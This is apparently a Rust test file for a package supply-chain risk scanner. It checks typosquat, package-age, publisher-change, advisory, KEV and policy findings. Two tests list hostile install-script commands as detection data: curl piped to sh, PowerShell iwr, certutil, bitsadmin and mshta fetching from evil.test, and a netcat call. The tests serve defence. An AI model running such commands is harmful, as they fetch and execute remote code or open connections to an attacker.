    assert_eq!(
        report(meta, Ecosystem::Pypi, None, None, &[], Profile::PYPI, NOW).exit_code(),
        1
    );
}

#[test]
fn pypi_reports_its_missing_signals() {
    let report = report(meta(), Ecosystem::Pypi, None, None, &[], Profile::PYPI, NOW);
    for expected in ["maintainers", "downloads", "scorecard", "license"] {
        assert!(
            report.not_checked.contains(&expected),
            "{expected}: {:?}",
            report.not_checked
        );
    }
    assert_eq!(report.ecosystem, Ecosystem::Pypi);
}

#[test]
fn pypi_typosquat_uses_the_pypi_seed() {
    let mut meta = meta();
    meta.name = "request".to_string();
    let findings = assess(&meta, Ecosystem::Pypi, &[], &Profile::PYPI, NOW);
    let finding = finding(&findings, "typosquat");
    assert_eq!(finding.severity, Severity::High);
    assert!(finding.detail.contains("requests"));
}

#[test]
fn npm_names_are_not_flagged_against_the_pypi_seed() {
    let mut meta = meta();
    meta.name = "expres".to_string();
    let findings = assess(&meta, Ecosystem::Pypi, &[], &Profile::PYPI, NOW);
    assert!(!findings.iter().any(|finding| finding.id == "typosquat"));
}

#[test]
fn a_typosquat_of_a_local_dependency_is_high_risk() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();
    let local = vec!["cross-env".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &local, &Profile::NPM, NOW);
    let finding = finding(&findings, "typosquat");
    assert_eq!(finding.severity, Severity::High);
    assert!(finding.detail.contains("already in your lockfile"));
    assert_eq!(finding.evidence[1].label, "already installed");
}

#[test]
fn a_known_package_is_not_flagged_against_a_similar_local_one() {
    let mut meta = meta();
    meta.name = "preact".to_string();
    let local = vec!["react".to_string()];
    assert!(assess(&meta, Ecosystem::Npm, &local, &Profile::NPM, NOW).is_empty());
}

#[test]
fn a_new_package_is_a_warning() {
    let mut meta = meta();
    meta.first_published_at = Some(NOW - 2 * date::SECONDS_PER_DAY);
    meta.published_at = meta.first_published_at;
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(ids(&findings), vec!["fresh-package"]);
    assert_eq!(finding(&findings, "fresh-package").severity, Severity::Warn);
}

#[test]
fn a_package_exactly_seven_days_old_is_not_fresh() {
    let mut meta = meta();
    meta.first_published_at = Some(NOW - FRESH_DAYS * date::SECONDS_PER_DAY);
    meta.published_at = meta.first_published_at;
    assert!(assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty());
}

#[test]
fn a_recent_version_on_an_old_package_is_only_info() {
    let mut meta = meta();
    meta.published_at = Some(NOW - 2 * date::SECONDS_PER_DAY);
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(ids(&findings), vec!["fresh-version"]);
    assert_eq!(finding(&findings, "fresh-version").severity, Severity::Info);
}

#[test]
fn future_timestamps_do_not_panic_or_alert() {
    let mut meta = meta();
    meta.first_published_at = Some(NOW + 400 * date::SECONDS_PER_DAY);
    meta.published_at = meta.first_published_at;
    assert!(assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty());
}

#[test]
fn a_different_existing_maintainer_is_information() {
    let mut meta = meta();
    meta.publisher = Some("bob".to_string());
    meta.maintainers = vec!["alice".to_string(), "bob".to_string()];
    meta.release.previous_publisher = Some("alice".to_string());
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "publisher-changed");
    assert_eq!(finding.severity, Severity::Info);
    assert!(!ids(&findings).contains(&"publisher-not-maintainer"));
}

#[test]
fn a_publisher_new_to_history_is_called_out() {
    let mut meta = meta();
    meta.publisher = Some("bob".to_string());
    meta.maintainers = vec!["alice".to_string(), "bob".to_string()];
    meta.release.previous_publisher = Some("alice".to_string());
    meta.release.publishers = vec!["alice".to_string(), "carol".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "publisher-changed");
    assert_eq!(finding.severity, Severity::Info);
    assert!(
        finding
            .detail
            .contains("has not published this package before"),
        "{finding:?}"
    );
}

#[test]
fn a_returning_publisher_names_the_last_release_date() {
    let mut meta = meta();
    meta.publisher = Some("bob".to_string());
    meta.maintainers = vec!["alice".to_string(), "bob".to_string()];
    meta.release.previous_publisher = Some("alice".to_string());
    meta.release.publishers = vec!["alice".to_string(), "bob".to_string()];
    let last = NOW - 400 * date::SECONDS_PER_DAY;
    meta.release.publisher_last_at = Some(last);
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "publisher-changed");
    assert!(
        finding.detail.contains(&format!(
            "last published this package on {}",
            date::format_date(last)
        )),
        "{finding:?}"
    );
}

#[test]
fn install_commands_are_matched_by_basename_and_windows_suffix() {
    for risky in [
        "powershell.exe -c iwr https://evil.test/x",
        "pwsh.exe -c iwr https://evil.test/x",
        "curl.exe https://evil.test/x",
        "/usr/bin/curl https://evil.test/x | sh",
        "C:\\Windows\\System32\\curl.exe https://evil.test/x",
        "certutil -urlcache -f https://evil.test/x y",
        "bitsadmin /transfer job https://evil.test/x y",
        "mshta https://evil.test/x",
        "iwr https://evil.test/x",
        "irm https://evil.test/x",
    ] {
        assert!(risky_install_command(risky), "{risky}");
    }
    for safe in ["node scripts/evaluate.js", "bash -c \"echo hi\""] {
        assert!(!risky_install_command(safe), "{safe}");
    }
}

#[test]
fn install_commands_are_classified_by_whole_words() {
    for risky in [
        "python3 -c \"import urllib.request\"",
        "pwsh -c iwr https://evil.test/x",
        "perl -e 'print 1'",
        "ruby -e 'puts 1'",
        "php -r 'echo 1;'",
        "node --eval 'console.log(1)'",
        "nc evil.test 4444",
        "bash -c \"curl https://evil.test | sh\"",
    ] {
        assert!(risky_install_command(risky), "{risky}");
    }
    for safe in [
        "node scripts/evaluate.js",
        "node build.js",
        "bash -c \"echo hi\"",
        "npm run build",
    ] {
        assert!(!risky_install_command(safe), "{safe}");
    }
}

#[test]
fn automation_and_unlisted_accounts_do_not_claim_a_maintainer_change() {
    let mut automation = meta();
    automation.publisher = Some("GitHub Actions".to_string());
    automation.release.previous_publisher = Some("alice".to_string());
    let findings = assess(&automation, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(!ids(&findings).contains(&"publisher-changed"));

    let mut empty = meta();
    empty.publisher = Some("bob".to_string());
    empty.maintainers.clear();
    empty.release.previous_publisher = Some("alice".to_string());
    let findings = assess(&empty, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(!ids(&findings).contains(&"publisher-changed"));
}

#[test]
fn a_new_account_is_only_the_existing_warning() {
    let mut meta = meta();
    meta.publisher = Some("mallory".to_string());
    meta.maintainers = vec!["alice".to_string()];
    meta.release.previous_publisher = Some("alice".to_string());
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(ids(&findings).contains(&"publisher-not-maintainer"));
    assert!(!ids(&findings).contains(&"publisher-changed"));
    assert!(
        finding(&findings, "publisher-not-maintainer")
            .detail
            .contains("previous release was published by 'alice'")
    );
}

#[test]
fn publisher_not_in_maintainers_is_a_warning() {
    let mut meta = meta();
    meta.publisher = Some("mallory".to_string());
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(ids(&findings), vec!["publisher-not-maintainer"]);
    assert!(
        finding(&findings, "publisher-not-maintainer")
            .detail
            .contains("mallory")
    );
}

#[test]
fn crates_publisher_mismatch_is_information_only() {
    let mut meta = meta();
    meta.maintainers = vec!["rust-lang-owner".to_string()];
    meta.publisher = Some("BurntSushi".to_string());
    let findings = assess(&meta, Ecosystem::CratesIo, &[], &Profile::CRATES, NOW);
    let finding = finding(&findings, "publisher-not-maintainer");
    assert_eq!(finding.severity, Severity::Info);
}

#[test]
fn team_owned_packages_do_not_judge_the_publisher() {
    let mut meta = meta();
    meta.maintainers = vec![
        "Manishearth".to_string(),
        "github:unicode-org:icu4x-release".to_string(),
    ];
    meta.publisher = Some("robertbastian".to_string());
    assert!(assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty());
}

#[test]
fn maintainer_matching_is_case_insensitive() {
    let mut meta = meta();
    meta.publisher = Some("Alice".to_string());
    assert!(assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty());
}

#[test]
fn an_empty_maintainer_list_does_not_trigger_a_mismatch() {
    let mut meta = meta();
    meta.maintainers.clear();
    meta.publisher = Some("mallory".to_string());
    assert!(assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty());
}

#[test]
fn ci_publishers_are_not_maintainer_mismatches() {
    // Real npm data: express@5.3.0 is published through trusted publishing
    // and reports "_npmUser": "GitHub Actions".
    for publisher in [
        "GitHub Actions",
        "github actions",
        "npm",
        "npm-cli",
        "GitLab CI",
        "CircleCI",
        "Travis CI",
        "Azure Pipelines",
        "dependabot[bot]",
    ] {
        let mut meta = meta();
        meta.publisher = Some(publisher.to_string());
        assert!(
            assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW).is_empty(),
            "{publisher} should not be treated as a human publisher"
        );
    }
}

#[test]
fn one_edit_typosquat_is_high_risk() {
    let mut meta = meta();
    meta.name = "expres".to_string();
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(finding(&findings, "typosquat").severity, Severity::High);
    assert_eq!(
        report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW).exit_code(),
        2
    );
}

#[test]
fn two_edit_typosquat_is_a_warning() {
    let mut meta = meta();
    meta.name = "expreszz".to_string();
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(finding(&findings, "typosquat").severity, Severity::Warn);
    assert_eq!(
        report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW).exit_code(),
        1
    );
}

#[test]
fn a_transposed_typosquat_is_high_risk_and_not_age_suppressed() {
    let mut meta = meta();
    meta.name = "lodahs".to_string();
    let findings = report(
        meta.clone(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(
        finding(&findings.findings, "typosquat").severity,
        Severity::High
    );
    assert_eq!(findings.exit_code(), 2);
}

#[test]
fn homoglyph_typosquat_is_high_risk() {
    let mut meta = meta();
    meta.name = "1odash".to_string();
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let typosquat = finding(&findings, "typosquat");
    assert_eq!(typosquat.severity, Severity::High);
    assert!(typosquat.detail.contains("lookalike"));
}

#[test]
fn deprecated_versions_are_a_warning() {
    let mut meta = meta();
    meta.deprecated = Some("use v2".to_string());
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(finding(&findings, "deprecated").severity, Severity::Warn);
}

#[test]
fn missing_repository_is_only_info() {
    let mut meta = meta();
    meta.repository = None;
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(ids(&findings), vec!["no-repository"]);
    // Give it an answered advisory lookup, so only the repository is missing.
    let answered = AdvisoryList {
        advisories: Vec::new(),
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };
    assert_eq!(
        report(
            meta,
            Ecosystem::Npm,
            None,
            Some(&answered),
            &[],
            Profile::NPM,
            NOW
        )
        .exit_code(),
        0
    );
}

#[test]
fn every_finding_cites_evidence() {
    let mut meta = meta();
    meta.name = "expres".to_string();
    meta.deprecated = Some("old".to_string());
    meta.repository = None;
    meta.publisher = Some("mallory".to_string());
    meta.install_scripts.push(InstallScript {
        name: "postinstall".to_string(),
        command: "node setup.js".to_string(),
    });
    for finding in assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW) {
        assert!(
            !finding.evidence.is_empty(),
            "finding {} has no evidence",
            finding.id
        );
        assert!(
            finding
                .evidence
                .iter()
                .any(|evidence| evidence.url.is_some()),
            "finding {} has no link",
            finding.id
        );
    }
}

#[test]
fn report_carries_registry_facts_through() {
    let mut meta = meta();
    meta.deprecated = Some("old".to_string());
    let report = report(
        meta,
        Ecosystem::Npm,
        Some(1234),
        None,
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(report.ecosystem, Ecosystem::Npm);
    assert_eq!(report.weekly_downloads, Some(1234));
    assert_eq!(report.maintainers, vec!["alice"]);
    assert_eq!(report.publisher.as_deref(), Some("alice"));
}

fn list(advisories: Vec<Advisory>) -> AdvisoryList {
    AdvisoryList {
        advisories,
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    }
}

fn advisory(id: &str, severity: Severity) -> Advisory {
    Advisory {
        id: id.to_string(),
        summary: "a real vulnerability".to_string(),
        severity,
        aliases: vec!["CVE-2000-0001".to_string()],
        url: format!("https://osv.dev/vulnerability/{id}"),
        fixed_versions: Vec::new(),
        details_missing: false,
        epss: None,
        kev: None,
    }
}

#[test]
fn advisories_become_findings_with_links() {
    let advisories = [advisory("GHSA-aaaa", Severity::High)];
    let findings = advisory_findings(&advisories, &meta());
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, Severity::High);
    assert_eq!(findings[0].id, "advisory");
    assert!(findings[0].title.contains("GHSA-aaaa"));
    assert_eq!(
        findings[0].evidence[0].url.as_deref(),
        Some("https://osv.dev/vulnerability/GHSA-aaaa")
    );
}

#[test]
fn a_malicious_advisory_is_a_known_malicious_high_with_removal_advice() {
    let findings = advisory_findings(&[advisory("MAL-2024-1", Severity::High)], &meta());
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].id, "known-malicious");
    assert_eq!(findings[0].severity, Severity::High);
    assert_eq!(findings[0].confidence(), Confidence::High);
    assert!(
        findings[0].detail.contains("remove"),
        "{}",
        findings[0].detail
    );
    assert!(
        findings[0].detail.contains("Do not upgrade"),
        "malware is not fixed by an upgrade: {}",
        findings[0].detail
    );
    assert!(findings[0].evidence.iter().any(
        |evidence| evidence.url.as_deref() == Some("https://osv.dev/vulnerability/MAL-2024-1")
    ));
}

#[test]
fn a_routed_private_name_cross_references_a_malicious_public_record() {
    let mut routed = meta();
    routed.routed = true;
    routed.public = crate::registry::PublicProbe::Known {
        latest: Some("1.0.0".to_string()),
        versions: vec!["1.0.0".to_string()],
    };
    routed.registry_url = "https://npm.internal.example/some-package".to_string();
    let findings = advisory_findings(&[advisory("MAL-2024-1", Severity::High)], &routed);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].id, "known-malicious");
    assert_eq!(
        findings[0].severity,
        Severity::Info,
        "a public MAL record cannot be a HIGH verdict on a private package"
    );
    assert!(findings[0].detail.contains("private registry"));
    assert!(findings[0].evidence.iter().any(
        |evidence| evidence.url.as_deref() == Some("https://osv.dev/vulnerability/MAL-2024-1")
    ));
    assert!(findings[0].evidence.iter().any(
        |evidence| evidence.url.as_deref() == Some("https://npm.internal.example/some-package")
    ));
}

#[test]
fn a_routed_name_with_the_probe_disabled_is_still_a_cross_reference() {
    let mut routed = meta();
    routed.routed = true;
    // `probe_public = false` leaves the probe at its NotApplicable default.
    routed.public = crate::registry::PublicProbe::NotApplicable;
    routed.registry_url = "https://npm.internal.example/some-package".to_string();
    let findings = advisory_findings(&[advisory("MAL-2024-1", Severity::High)], &routed);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, Severity::Info);
    assert!(findings[0].detail.contains("private registry"));
}

#[test]
fn an_unchecked_routed_name_still_says_the_public_copy_was_not_checked() {
    let mut routed = meta();
    routed.routed = true;
    routed.public = crate::registry::PublicProbe::Unchecked;
    let findings = advisory_findings(&[advisory("MAL-2024-1", Severity::High)], &routed);
    assert_eq!(findings[0].severity, Severity::Info);
    assert!(findings[0].detail.contains("could not be checked"));
}

#[test]
fn a_malicious_advisory_offers_no_upgrade() {
    let list = list(vec![fixed_advisory("MAL-2024-1", &["1.0.1"])]);
    let report = advice_report(meta(), Some(&list));
    assert!(report.upgrades.is_empty(), "{:?}", report.upgrades);
}

#[test]
fn a_high_advisory_exits_two() {
    let advisories = list(vec![advisory("GHSA-bbbb", Severity::High)]);
    let report = report(
        meta(),
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(report.exit_code(), 2);
    assert_eq!(report.advisories.len(), 1);
}

#[test]
fn hidden_advisories_are_disclosed() {
    let advisories = AdvisoryList {
        advisories: vec![advisory("GHSA-eeee", Severity::Warn)],
        hidden: 15,
        stale_seconds: None,
        threat_error: None,
    };
    let report = report(
        meta(),
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
    );
    let note = report
        .findings
        .iter()
        .find(|finding| finding.id == "advisories-truncated")
        .expect("truncation must be disclosed");
    assert_eq!(note.severity, Severity::Info);
    assert!(note.detail.contains("15 additional advisories"));
    assert_eq!(report.hidden_advisories, 15);
}

#[test]
fn a_low_advisory_is_informational() {
    let advisories = list(vec![advisory("GHSA-cccc", Severity::Info)]);
    let report = report(
        meta(),
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(report.exit_code(), 0);
}

/// An outage is missing information, not a finding: it belongs in
/// `not_checked`, and the run still exits 1.
#[test]
fn an_advisory_outage_is_not_a_finding() {
    let report = report(meta(), Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert_eq!(
        report.exit_code(),
        1,
        "a report without advisories is not clean"
    );
    assert!(
        report.findings.is_empty(),
        "an outage is not evidence about the package: {:?}",
        report.findings
    );
    assert!(
        report
            .not_checked
            .contains(&"advisories (source unavailable)"),
        "{:?}",
        report.not_checked
    );
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("nothing about known vulnerabilities")),
        "{:?}",
        report.notes
    );
}

#[test]
fn an_ecosystem_without_coverage_gets_its_own_finding_id() {
    let report = report(meta(), Ecosystem::Jsr, None, None, &[], Profile::JSR, NOW);
    let coverage = report
        .findings
        .iter()
        .find(|finding| finding.id == "advisory-coverage-missing")
        .expect("a coverage gap must not reuse the outage id");
    assert_eq!(coverage.severity, Severity::Info);
    assert!(
        report
            .findings
            .iter()
            .all(|finding| finding.id != "advisory-check-unavailable"),
        "an ecosystem gap is not an outage"
    );
}

#[test]
fn a_kev_listing_is_its_own_warning() {
    let mut item = advisory("GHSA-aaaa", Severity::High);
    item.epss = Some(crate::exploit::EpssScore {
        cve: "CVE-2000-0001".to_string(),
        epss: 0.42,
        percentile: 0.94,
    });
    item.kev = Some(crate::exploit::KevEntry {
        cve: "CVE-2000-0001".to_string(),
        date_added: "2024-03-01".to_string(),
        ransomware: true,
        vendor: "Acme".to_string(),
        product: "Widget".to_string(),
    });
    let findings = advisory_findings(&[item], &meta());
    let exploited = findings
        .iter()
        .find(|finding| finding.id == "known-exploited")
        .expect("KEV listing must produce a finding");
    assert_eq!(exploited.severity, Severity::Warn);
    assert_eq!(exploited.confidence(), Confidence::High);
    assert!(exploited.detail.contains("0.420"));
    assert!(exploited.detail.contains("94th percentile"));
    assert!(exploited.detail.contains("ransomware"));
    assert!(
            exploited
                .evidence
                .iter()
                .any(|evidence| evidence.url.as_deref()
                    == Some("https://www.cisa.gov/known-exploited-vulnerabilities-catalog?search_api_fulltext=CVE-2000-0001"))
        );
    let advisory_finding = findings
        .iter()
        .find(|finding| finding.id == "advisory")
        .expect("the advisory stays WARN-or-higher on its own");
    assert_eq!(advisory_finding.severity, Severity::High);
    assert!(
        advisory_finding
            .evidence
            .iter()
            .any(|evidence| evidence.label == "EPSS")
    );
}

#[test]
fn epss_alone_never_escalates_an_advisory() {
    let mut item = advisory("GHSA-bbbb", Severity::Info);
    item.epss = Some(crate::exploit::EpssScore {
        cve: "CVE-2000-0001".to_string(),
        epss: 0.97,
        percentile: 0.99,
    });
    let findings = advisory_findings(&[item], &meta());
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].severity, Severity::Info);
    assert!(
        !findings
            .iter()
            .any(|finding| finding.id == "known-exploited")
    );
}

#[test]
fn failed_exploit_lookup_is_info_and_does_not_fail_the_run() {
    let mut advisories = list(vec![advisory("GHSA-cccc", Severity::High)]);
    advisories.threat_error = Some("CISA KEV: boom".to_string());
    let report = report(
        meta(),
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(report.exit_code(), 2, "the advisory still decides the exit");
    assert!(
        report
            .not_checked
            .contains(&"exploit data (source unavailable)"),
        "{:?}",
        report.not_checked
    );
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("CISA KEV: boom")),
        "a failed lookup must be disclosed: {:?}",
        report.notes
    );
}

#[test]
fn a_low_scorecard_only_matters_when_the_publisher_changed() {
    let mut meta = meta(); // publisher "alice" is a maintainer: no publisher finding
    meta.scorecard = Some(crate::scorecard::Scorecard {
        overall: 3.2,
        date: "2026-08-24T00:00:00Z".to_string(),
        checks: vec![
            crate::scorecard::ScorecardCheck {
                name: "Maintained".to_string(),
                score: 2,
            },
            crate::scorecard::ScorecardCheck {
                name: "Signed-Releases".to_string(),
                score: -1,
            },
        ],
    });
    let unchanged = report(
        meta.clone(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
    );
    assert!(
        !unchanged
            .findings
            .iter()
            .any(|finding| finding.id == "low-scorecard")
    );
    assert_eq!(unchanged.scorecard.as_ref().map(|s| s.overall), Some(3.2));

    let mut changed = meta;
    changed.publisher = Some("mallory".to_string());
    let changed_report = report(changed, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    let finding = finding(&changed_report.findings, "low-scorecard");
    assert_eq!(finding.severity, Severity::Info);
    assert!(finding.detail.contains("3.2/10"));
    assert!(finding.detail.contains("Maintained 2"));
    assert!(!finding.detail.contains("Signed-Releases"));
    assert!(
        finding
            .evidence
            .iter()
            .any(|evidence| evidence.url.as_deref()
                == Some(
                    "https://securityscorecards.dev/viewer/?uri=github.com/alice/some-package"
                ))
    );
}

#[test]
fn a_missing_scorecard_is_not_checked_not_clean() {
    let report = report(meta(), Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert!(report.scorecard.is_none());
    assert!(report.not_checked.contains(&"scorecard"));
}

#[test]
fn policy_age_and_download_limits_are_inclusive() {
    let mut policy = crate::allowlist::Policy {
        min_age_days: Some(30),
        min_weekly_downloads: Some(100),
        ..crate::allowlist::Policy::default()
    };
    let mut old = meta();
    old.first_published_at = Some(NOW - 30 * date::SECONDS_PER_DAY);
    let report = report_with_policy(
        old.clone(),
        Ecosystem::Npm,
        Some(100),
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id.starts_with("policy-"))
    );

    let mut young = old;
    young.first_published_at = Some(NOW - 29 * date::SECONDS_PER_DAY);
    let report = report_with_policy(
        young,
        Ecosystem::Npm,
        Some(99),
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert_eq!(
        finding(&report.findings, "policy-min-age").severity,
        Severity::Warn
    );
    let downloads = finding(&report.findings, "policy-min-downloads");
    assert!(downloads.detail.contains("99"));
    assert!(downloads.detail.contains("100"));

    policy.severity = Some(Severity::Info);
    let report = report_with_policy(
        report_meta_young(),
        Ecosystem::Npm,
        Some(1),
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert_eq!(
        finding(&report.findings, "policy-min-age").severity,
        Severity::Info
    );
}

#[test]
fn policy_release_age_flags_only_young_versions() {
    let policy = crate::allowlist::Policy {
        min_release_age_days: Some(3),
        ..crate::allowlist::Policy::default()
    };
    let mut young = meta();
    young.published_at = Some(NOW - 2 * date::SECONDS_PER_DAY);
    let report = report_with_policy(
        young,
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert_eq!(
        finding(&report.findings, "policy-min-release-age").severity,
        Severity::Warn
    );

    let mut old = meta();
    old.published_at = Some(NOW - 3 * date::SECONDS_PER_DAY);
    let report = report_with_policy(
        old,
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-min-release-age"),
        "exactly N days old is not younger than N"
    );
}

#[test]
fn a_missing_release_time_is_not_checked_not_young() {
    let policy = crate::allowlist::Policy {
        min_release_age_days: Some(3),
        ..crate::allowlist::Policy::default()
    };
    let mut unknown = meta();
    unknown.published_at = None;
    let report = report_with_policy(
        unknown,
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-min-release-age")
    );
    assert!(report.not_checked.contains(&"release age"));
}

#[test]
fn a_release_age_policy_never_gates_a_security_upgrade() {
    let policy = crate::allowlist::Policy {
        min_release_age_days: Some(30),
        ..crate::allowlist::Policy::default()
    };
    let advisories = list(vec![fixed_advisory("GHSA-a", &["1.0.1"])]);
    let mut young = meta();
    young.published_at = Some(NOW - date::SECONDS_PER_DAY);
    let report = report_with_policy(
        young,
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(
        report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-min-release-age")
    );
    assert_eq!(
        report.upgrades[0].recommended.as_deref(),
        Some("1.0.1"),
        "a security target must never be gated by release age"
    );
}

#[test]
fn policy_provenance_requires_a_published_attestation() {
    let policy = crate::allowlist::Policy {
        require_provenance: Some(true),
        ..crate::allowlist::Policy::default()
    };
    let mut missing = meta();
    missing.provenance = crate::model::Provenance::Missing;
    let report = report_with_policy(
        missing,
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert_eq!(
        finding(&report.findings, "policy-provenance").severity,
        Severity::Warn
    );

    let report = report_with_policy(
        meta(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-provenance"),
        "an ecosystem without attestations is unknown, not missing"
    );
}

#[test]
fn policy_advisory_severity_catches_only_higher_advisories() {
    let policy = crate::allowlist::Policy {
        max_advisory_severity: Some(Severity::Warn),
        ..crate::allowlist::Policy::default()
    };
    let advisories = list(vec![
        advisory("GHSA-low", Severity::Info),
        advisory("GHSA-medium", Severity::Warn),
        advisory("GHSA-high", Severity::High),
    ]);
    let report = report_with_policy(
        meta(),
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    let hits: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|finding| finding.id == "policy-advisory-severity")
        .collect();
    assert_eq!(hits.len(), 1);
    assert!(hits[0].title.contains("GHSA-high"));
}

#[test]
fn policy_license_lists_split_allow_and_deny() {
    let policy = crate::allowlist::Policy {
        allowed_licenses: vec!["Apache-2.0".to_string()],
        denied_licenses: vec!["GPL-3.0-only".to_string()],
        ..crate::allowlist::Policy::default()
    };
    let mut meta = meta();
    meta.license = Some("MIT".to_string());
    let report = report_with_policy(
        meta.clone(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert_eq!(
        finding(&report.findings, "policy-license").severity,
        Severity::Warn
    );

    meta.license = Some("GPL-3.0".to_string());
    let report = report_with_policy(
        meta,
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    let denied = finding(&report.findings, "policy-license-denied");
    assert_eq!(denied.severity, Severity::High);
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-license")
    );
}

#[test]
fn an_unknown_license_is_always_not_checked() {
    let policy = crate::allowlist::Policy {
        allowed_licenses: vec!["MIT".to_string()],
        ..crate::allowlist::Policy::default()
    };
    let report = report_with_policy(
        meta(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &policy,
    );
    assert!(report.not_checked.contains(&"license"));
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "policy-license")
    );

    let report = report_with_policy(
        meta(),
        Ecosystem::Npm,
        None,
        None,
        &[],
        Profile::NPM,
        NOW,
        &crate::allowlist::Policy::default(),
    );
    assert!(
        report.not_checked.contains(&"license"),
        "a missing license is always reported as not checked"
    );
}

fn report_meta_young() -> PackageMeta {
    let mut meta = meta();
    meta.first_published_at = Some(NOW - date::SECONDS_PER_DAY);
    meta
}

#[test]
fn advisory_findings_sort_above_registry_findings_of_lower_severity() {
    let mut meta = meta();
    meta.repository = None; // INFO
    let advisories = list(vec![advisory("GHSA-dddd", Severity::High)]);
    let report = report(
        meta,
        Ecosystem::Npm,
        None,
        Some(&advisories),
        &[],
        Profile::NPM,
        NOW,
    );
    assert_eq!(report.findings[0].severity, Severity::High);
    assert_eq!(report.findings[0].id, "advisory");
}
